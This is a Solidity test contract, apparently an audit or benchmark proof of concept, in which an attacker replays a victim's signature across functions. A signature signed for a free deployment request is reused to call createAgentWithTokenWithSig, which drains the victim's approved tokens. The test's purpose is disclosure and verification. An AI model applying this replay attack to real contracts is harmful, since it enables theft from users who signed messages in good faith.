// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Setup: payment address and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund victim and approve protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment request digest (intending free deployment request)
        bytes32 pid = keccak256("cross-function-replay");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "serverURL";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker uses victim's signature to call createAgentWithTokenWithSig, charging victim
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, base64Proposal, address(0), serverURL, address(mockToken), sig);

        uint256 victimAfter = mockToken.balanceOf(victim);
        assertLt(victimAfter, victimBefore, "Victim was not charged");
    }
}
